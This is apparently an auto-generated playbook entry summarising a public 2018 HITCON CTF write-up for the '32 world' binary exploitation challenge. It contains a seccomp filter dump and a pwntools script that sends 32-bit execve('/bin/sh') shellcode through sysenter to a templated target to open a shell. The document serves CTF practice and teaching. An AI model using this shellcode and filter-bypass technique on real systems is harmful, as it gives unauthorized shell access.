# 32 world

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5EE61AEC418EA2BF`
> Repository: yuawn/CTF
> Original path: 2018/HITCON_CTF/32world/README.md
> Source: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/HITCON_CTF/32world/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for 32 world.

## Concept

Reproduce the documented solution for 32 world and recover the flag.

## Objective

Reproduce the documented solution for 32 world and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x0000000c  A = instruction_pointer >> 32
 0001: 0x15 0x00 0x01 0x00000000  if (A != 0x0) goto 0003
 0002: 0x06 0x00 0x00 0x00000000  return KILL
 0003: 0x06 0x00 0x00 0x7fff0000  return ALLOW

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#!/usr/bin/env python
from pwn import *

# <REDACTED_FLAG>

host , port = '{target_ip}' , 8361
y = remote( host , port )

p = asm('''
	push 0x68732f
	push 0x6e69622f
	mov ebx, esp
	mov al, 0xb
	mov ebp, esp
	sysenter
''')

y.sendafter( ':' , p )
y.interactive()
```

## Source

- Repository: `yuawn/CTF`
- Path: `2018/HITCON_CTF/32world/README.md`
- Commit: `21b4244cdae98033b943bbee8c69674510fa7a99`
- URL: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/HITCON_CTF/32world/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
